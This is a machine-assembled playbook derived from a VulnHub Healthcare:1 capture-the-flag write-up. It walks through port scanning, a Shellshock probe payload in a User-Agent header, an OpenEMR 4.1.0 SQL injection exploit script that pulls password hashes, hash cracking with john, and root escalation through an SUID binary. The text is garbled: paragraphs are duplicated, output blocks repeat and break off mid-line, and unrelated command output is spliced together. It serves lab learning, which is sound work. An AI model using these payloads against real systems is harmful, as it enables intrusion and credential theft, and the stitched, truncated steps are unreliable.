# Healthcare: 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-06C67C046CBE2E6E`
> Repository: siunam321/CTF-Writeups
> Original path: VulnHub/Healthcare:1/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/VulnHub/Healthcare:1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** intermediate

## Description

Welcome to my another writeup! In this VulnHub Healthcare: 1 box, you'll learn: Content discovery via gobuster, exploiting OpenEMR 4.1.0 SQL injection with error-based SQL injection, cracking password hashes, privilege escalation via SUID binary and PATH environment variable injection, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this VulnHub Healthcare: 1 box, you'll learn: Content discovery via gobuster, exploiting OpenEMR 4.1.0 SQL injection with error-based SQL injection, cracking password hashes, privilege escalation via SUID binary and PATH environment variable injection, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Healthcare: 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- FTP on TCP port 21
- HTTP on TCP port 80
- HTTP on TCP port 80 (command 2)

## Tools

nmap, gobuster, nikto, curl, wget, netcat, socat, python, strings, file, john

## Phases

### enumeration: Service Enumeration

Host discovery: Target machine IP address: {target_ip} Attacker machine IP address: {target_ip} Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 2 ports are opened:

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:08:52(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:08:55(HKT)]
└> export LHOST=`ifconfig eth0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:08:26(HKT)]
└> sudo netdiscover -r {target_ip}/24
[...]
 4 Captured ARP Req/Rep packets, from 4 hosts.   Total size: 240                                          
 _____________________________________________________________________________
   IP            At MAC Address     Count     Len  MAC Vendor / Hostname      
 -----------------------------------------------------------------------------
 {target_ip}      00:50:56:c0:00:08      1      60  VMware, Inc.                                           
 {target_ip}      00:50:56:ef:bb:e8      1      60  VMware, Inc.                                           
 {target_ip}     00:0c:29:bc:78:33      1      60  VMware, Inc.                                           
 {target_ip}    00:50:56:f7:3f:20      1      60  VMware, Inc.
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:09:02(HKT)]
└> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN scanning/rustscan.txt
[...]
Open {target_ip}:80
Open {target_ip}:21
[...]
PORT   STATE SERVICE REASON  VERSION
21/tcp open  ftp     syn-ack ProFTPD 1.3.3d
80/tcp open  http    s

### analysis: FTP on TCP port 21

Try anonymous (Guest) login: Nope. We need credentials to login.

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:09:51(HKT)]
└> ftp $RHOSTS
Connected to {target_ip}.
220 ProFTPD 1.3.3d Server (ProFTPD Default Installation) [{target_ip}]
Name ({target_ip}:siunam): anonymous
331 Password required for anonymous
Password:
530 Login incorrect.
ftp: Login failed
```

### analysis: HTTP on TCP port 80

Home page: In here, we can see that it's just a HTML template. /robots.txt: In /robots.txt, we can see there're a few endpoints. After some trial and error, only /addon-modules/ exists: Hmm... That directory can only be viewed from localhost? Nikto vulnerability scan: According to Nikto's scan result, the /cgi-bin/test.cgi seems like vulnerable to Shellshock vulnerability. Shellshock is a vulnerability in Bash shell, which allows attackers to achieve RCE (Remote Code Execution). /cgi-bin/test.cg

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:12:34(HKT)]
└> curl http://$RHOSTS/robots.txt
# $Id: robots.txt 410967 2009-08-06 19:44:54Z oden $
# $HeadURL: svn+ssh://svn.mandriva.com/svn/packages/cooker/apache-conf/current/SOURCES/robots.txt $
# exclude help system from robots
User-agent: *
Disallow: /manual/
Disallow: /manual-2.2/
Disallow: /addon-modules/
Disallow: /doc/
Disallow: /images/
# the next line is a spam bot trap, for grepping the logs. you should _really_ change this to something else...
Disallow: /all_our_e-mail_addresses
# same idea here...
Disallow: /admin/
# but allow htdig to index our doc-tree
#User-agent: htdig
#Disallow:
# disallow stress test
user-agent: stress-agent
Disallow: /
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:16:06(HKT)]
└> nikto -h $RHOSTS
[...]
+ /cgi-bin/test.cgi: Site appears vulnerable to the 'shellshock' vulnerability. See: http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6271
[...]
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:21:18(HKT)]
└> curl -H 'User-Agent: () { :; }; echo "VULNERABLE TO SHELLSHOCK"' http://$RHOSTS/cgi-bin/test.cgi
[...]
HTTP_USER_AGENT = () { :; }; echo "VULNERABLE TO SHELLSHOCK" 
[...]
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:09:18(HKT)]
└> gobuster dir -u http://$RHOSTS/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 
[...]
/images               (Status: 301) [Size: 338] [--> http://{target_ip}/images/]
/js                   (Status: 301) [Size: 334] [--> http://{target_ip}/js/]
/index                (Status: 200) [Size: 5031]
/fonts                (Status: 301) [Size: 337] [--> http://{target_ip}/fonts/]
/phpMyAdmin           (Status: 403) [Size: 59]
/css                  (Status: 301) [Size: 335] [--> http://{target_ip}/css/]
/vendor               (Status: 301) [Size: 338] [--> http://{target_ip}/vendor/]
/r

### analysis: HTTP on TCP port 80 (command 2)

Home page: In here, we can see that it's just a HTML template. /robots.txt: In /robots.txt, we can see there're a few endpoints. After some trial and error, only /addon-modules/ exists: Hmm... That directory can only be viewed from localhost? Nikto vulnerability scan: According to Nikto's scan result, the /cgi-bin/test.cgi seems like vulnerable to Shellshock vulnerability. Shellshock is a vulnerability in Bash shell, which allows attackers to achieve RCE (Remote Code Execution). /cgi-bin/test.cg

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:14:10(HKT)]
└> curl http://$RHOSTS/addon-modules/
This directory can only be viewed from localhost.
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:16:06(HKT)]
└> nikto -h $RHOSTS
[...]
+ /cgi-bin/test.cgi: Site appears vulnerable to the 'shellshock' vulnerability. See: http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6271
[...]
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:21:18(HKT)]
└> curl -H 'User-Agent: () { :; }; echo "VULNERABLE TO SHELLSHOCK"' http://$RHOSTS/cgi-bin/test.cgi
[...]
HTTP_USER_AGENT = () { :; }; echo "VULNERABLE TO SHELLSHOCK" 
[...]
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:09:18(HKT)]
└> gobuster dir -u http://$RHOSTS/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 
[...]
/images               (Status: 301) [Size: 338] [--> http://{target_ip}/images/]
/js                   (Status: 301) [Size: 334] [--> http://{target_ip}/js/]
/index                (Status: 200) [Size: 5031]
/fonts                (Status: 301) [Size: 337] [--> http://{target_ip}/fonts/]
/phpMyAdmin           (Status: 403) [Size: 59]
/css                  (Status: 301) [Size: 335] [--> http://{target_ip}/css/]
/vendor               (Status: 301) [Size: 338] [--> http://{target_ip}/vendor/]
/r

### analysis: HTTP on TCP port 80 (command 3)

Home page: In here, we can see that it's just a HTML template. /robots.txt: In /robots.txt, we can see there're a few endpoints. After some trial and error, only /addon-modules/ exists: Hmm... That directory can only be viewed from localhost? Nikto vulnerability scan: According to Nikto's scan result, the /cgi-bin/test.cgi seems like vulnerable to Shellshock vulnerability. Shellshock is a vulnerability in Bash shell, which allows attackers to achieve RCE (Remote Code Execution). /cgi-bin/test.cg

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:17:42(HKT)]
└> curl -s http://$RHOSTS/cgi-bin/test.cgi | html2text
Date: Mon Aug 21 10:17:44 2023
===============================================================================
****** It worked! ******
This script runs under: CGI/1.1
===============================================================================
ENV:
SCRIPT_NAME = /cgi-bin/test.cgi
SERVER_NAME = (Hidden for security purposes)
SERVER_ADMIN = (Hidden for security purposes)
REQUEST_METHOD = GET
HTTP_ACCEPT = */*
SCRIPT_FILENAME = (Hidden for security purposes)
SERVER_SOFTWARE = (Hidden for security purposes)
QUERY_STRING =
REMOTE_PORT = 48240
HTTP_USER_AGENT = curl/7.88.1
SERVER_SIGNATURE = Apache-AdvancedExtranetServer (Complete info hidden)
SERVER_PORT = (Hidden for security purposes)
REMOTE_ADDR = {target_ip}
SERVER_PROTOCOL = HTTP/1.1
PATH = (Hidden for security purposes)
REQUEST_URI = /cgi-bin/test.cgi
GATEWAY_INTERFACE = CGI/1.1
SERVER_ADDR = (Hidden for security purposes)
DOCUMENT_ROOT = (Hidden for security purposes)
HTTP_HOST = {target_ip}
MOD_PERL = (Hidden for security purposes)
UNIQUE_ID = ZOOcOH8AAAEAAAjc8GQAAAAE
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:16:06(HKT)]
└> nikto -h $RHOSTS
[...]
+ /cgi-bin/test.cgi: Site appears vulnerable to the 'shellshock' vulnerability. See: http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6271
[...]
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|17:21:18(HKT)]
└> curl -H 'User-Agent: () { :; }; echo "VULNERABLE TO SHELLSHOCK"' http://$RHOSTS/cgi-bin/test.cgi
[...]
HTTP_USER_AGENT = () { :; }; echo "VULNERABLE TO SHELLSHOCK" 
[...]
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:09:18(HKT)]
└> gobuster dir -u http://$RHOSTS/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 
[...]
/images               (Status: 301) [Size: 338] [--> http://{target_ip}/images/]
/js                   (Status: 301) [Size: 334] [--> http://{target_ip}/js/]
/index                (Status: 200) [Size: 5031]
/fonts                (Status: 301) [Size: 337] [--> http://{target_ip}/fonts/]
/phpMyAdmin           (Status: 403) [Size: 59]
/css                  (Status: 301) [Size: 335] [--> http://{target_ip}/css/]
/vendor               (Status: 301) [Size: 338] [--> http://{target_ip}/vendor/]
/r

### exploitation: Initial Foothold

Armed with above information, let's search for public exploits for this version of OpenEMR via searchsploit: Oh! OpenEMR version 4.1.0 is vulnerable to SQL injection? After some trial and error, only 49742.py Python exploit script works: Change the IP address of the URL: Run the exploit to extract username and password hash: However, I think the SQL injection vulnerability can be exploited in a different way. Instead of exploiting time-based SQL injection, we can also exploit error-based SQL inj

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:20:09(HKT)]
└> searchsploit OpenEMR 4.1
------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                           |  Path
------------------------------------------------------------------------------------------------------------------------- ---------------------------------
OpenEMR 4.1 - '/contrib/acog/print_form.php?formname' Traversal Local File Inclusion                                     | php/webapps/36650.txt
OpenEMR 4.1 - '/Interface/fax/fax_dispatch.php?File' 'exec()' Call Arbitrary Shell Command Execution                     | php/webapps/36651.txt
OpenEMR 4.1 - '/Interface/patient_file/encounter/load_form.php?formname' Traversal Local File Inclusion                  | php/webapps/36649.txt
OpenEMR 4.1 - '/Interface/patient_file/encounter/trend_form.php?formname' Traversal Local File Inclusion                 | php/webapps/36648.txt
OpenEMR 4.1 - 'note' HTML Injection                                                                                      | php/webapps/38654.txt
OpenEMR 4.1.0 - 'u' SQL Injection                                                                                        | php/webapps/49742.py
OpenEMR 4.1.1 - 'ofc_upload_image.php' Arbitrary File Upload                                                             | php/webapps/24492.php
OpenEMR 4.1.1 Patch 14 - Multiple Vulnerabilities                                                                        | php/webapps/28329.txt
OpenEMR 4.1.1 Patch 14 - SQL Injection / Privilege Escalation / Remote Code Execution (Metasploit)                       | php/remote/28408.rb
OpenEMR 4.1.2(7) - Multiple SQL Injections                                                                               | php/webapps/35518.txt
Openemr-4.1.0 - SQL Injection                                                                                            | php/webapps/17998.txt
------------------------------------------------------------------------------------------------------------------------- ---------------------------------
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:26:42(HKT)]
└> python3 49742.py

   ____                   ________  _______     __ __   ___ ____
  / __ \____  ___  ____  / ____/  |/  / __ \   / // /   john --wordlist=/usr/share/wordlists/rockyou.txt password_hashes.txt 
[...]
{Redacted}          (medical)     
{Redacted}           (admin)     
[...]
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:53:47(HKT)]
└> ftp $RHOSTS
[...]
Name ({target_ip}:siunam): medical
331 Passwor

### exploitation: Initial Foothold (command 2)

Armed with above information, let's search for public exploits for this version of OpenEMR via searchsploit: Oh! OpenEMR version 4.1.0 is vulnerable to SQL injection? After some trial and error, only 49742.py Python exploit script works: Change the IP address of the URL: Run the exploit to extract username and password hash: However, I think the SQL injection vulnerability can be exploited in a different way. Instead of exploiting time-based SQL injection, we can also exploit error-based SQL inj

Documented artifact:
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:21:07(HKT)]
└> searchsploit -m 49742     
  Exploit: OpenEMR 4.1.0 - 'u' SQL Injection
      URL: https://www.exploit-db.com/exploits/49742
     Path: /usr/share/exploitdb/exploits/php/webapps/49742.py
    Codes: N/A
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /home/siunam/ctf/VulnHub/Healthcare:1/49742.py

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:26:42(HKT)]
└> python3 49742.py

   ____                   ________  _______     __ __   ___ ____
  / __ \____  ___  ____  / ____/  |/  / __ \   / // /   john --wordlist=/usr/share/wordlists/rockyou.txt password_hashes.txt 
[...]
{Redacted}          (medical)     
{Redacted}           (admin)     
[...]
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:53:47(HKT)]
└> ftp $RHOSTS
[...]
Name ({target_ip}:siunam): medical
331 Passwor

### exploitation: Initial Foothold (command 3)

Armed with above information, let's search for public exploits for this version of OpenEMR via searchsploit: Oh! OpenEMR version 4.1.0 is vulnerable to SQL injection? After some trial and error, only 49742.py Python exploit script works: Change the IP address of the URL: Run the exploit to extract username and password hash: However, I think the SQL injection vulnerability can be exploited in a different way. Instead of exploiting time-based SQL injection, we can also exploit error-based SQL inj

```python
# edit url to point to your openemr instance
url = "http://{target_ip}/openemr/interface/login/validateUser.php?u="
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:26:42(HKT)]
└> python3 49742.py

   ____                   ________  _______     __ __   ___ ____
  / __ \____  ___  ____  / ____/  |/  / __ \   / // /   john --wordlist=/usr/share/wordlists/rockyou.txt password_hashes.txt 
[...]
{Redacted}          (medical)     
{Redacted}           (admin)     
[...]
...
┌[siunam♥Mercury]-(~/ctf/VulnHub/Healthcare:1)-[2023.08.21|18:53:47(HKT)]
└> ftp $RHOSTS
[...]
Name ({target_ip}:siunam): medical
331 Passwor

### analysis: apache to medical

Note: This step is not necessary. Since we cracked FTP user medical password, we can just use that password to authenticate, because I think the FTP is using user-based authentication: I'm user medical!

**Expected:** bash-4.1$ su medical 
Password: 
<REDACTED_SECRET> openemr]$ whoami; hostname; id; ip a
medical
localhost.localdomain
uid=500(medical) gid=500(medical) groups=500(medical),7(lp),19(floppy),22(cdrom),80(cdwriter),81(audio),82(video),83(dialout),100(users),490(polkituser),501(fuse)
1: lo:  mtu 16436 qdisc noqueue state UNKNOWN 
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 1500 qdisc pfifo_fast state UP qlen 1000
    link/ether 00:0c:29:bc:78:33 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/24 brd {target_ip} scope global eth0
    inet6 fe80::20c:29ff:febc:7833/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: medical to root

After gaining initial foothold on a target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Find system users: System user: almirant, medical Find kernel version: Kernel version: Linux {target_ip} Hmm... Very old Linux kernel version, maybe we can escalate our privilege via Kernel Exploits (KE)? SUID binaries: SUID (setuid) binary is a special permission that runs as the file owner privilege. Hmm... Lots of them are the default SUID binaries. However, there's o

```bash
clear
echo 'System Health Check'
echo ''
echo 'Scanning System'
sleep 2
ifconfig
fdisk -l
du -h
```

**Expected:** [medical@localhost openemr]$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
[...]
medical:x:500:500:PCLinuxOS Medical:/home/medical:/bin/bash
[...]
almirant:x:501:502:Almirant:/home/almirant:/bin/bash
[medical@localhost openemr]$ ls -lah /home
total 20K
drwxr-xr-x  5 root     root     4.0K Jul 29  2020 ./
drwxr-xr-x 21 root     root     4.0K Aug 21 10:07 ../
drwxr-xr-x 27 almirant almirant 4.0K Jul 29  2020 almirant/
drwxr-xr-x 31 medical  medical  4.0K Nov  5  2011 medical/
drwxr-xr-x  3 root     root     4.0K Nov  4  2011 mysql/
...
[medical@localhost openemr]$ uname -a; cat /etc/issue
Linux localhost.localdomain {target_ip}-pclos3.bfs #1 SMP PREEMPT Fri Jul 8 18:01:30 CDT 2011 i686 i686 i386 GNU/Linux
ZEN-mini release 2011 (PCLinuxOS) for i586
Kernel {target_ip}-pclos3.bfs on a Dual-processor i686 / \l
...
[medical@localhost openemr]$ find / -perm -4000 2>/dev/null
/usr/libexec/pt_chown
/usr/lib/ssh/ssh-keysign
/usr/lib/polkit-resolve-exe-helper
/usr/lib/polkit-1/polkit-agent-helper-1
/usr/lib/chromium-browser/chrome-sandbox
/usr/lib/polkit-grant-helper-pam
/usr/lib/polkit-set-default-helper
/usr/sbin/fileshareset
/usr/sbin/traceroute6
/usr/sbin/usernetctl
/usr/sbin/userhelper

### analysis: Rooted

root.txt:

**Expected:** [root@localhost openemr]# cat /root/root.txt
██    ██  ██████  ██    ██     ████████ ██████  ██ ███████ ██████      ██   ██  █████  ██████  ██████  ███████ ██████  ██ 
 ██  ██  ██    ██ ██    ██        ██    ██   ██ ██ ██      ██   ██     ██   ██ ██   ██ ██   ██ ██   ██ ██      ██   ██ ██ 
  ████   ██    ██ ██    ██        ██    ██████  ██ █████   ██   ██     ███████ ███████ ██████  ██   ██ █████   ██████  ██ 
   ██    ██    ██ ██    ██        ██    ██   ██ ██ ██      ██   ██     ██   ██ ██   ██ ██   ██ ██   ██ ██      ██   ██    
   ██     ██████   ██████         ██    ██   ██ ██ ███████ ██████      ██   ██ ██   ██ ██   ██ ██████  ███████ ██   ██ ██ 
                                                                                                                          
                                                                                                                          
Thanks for Playing!

Follow me at: http://v1n1v131r4.com

root hash: {Redacted}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `VulnHub/Healthcare:1/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/VulnHub/Healthcare:1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
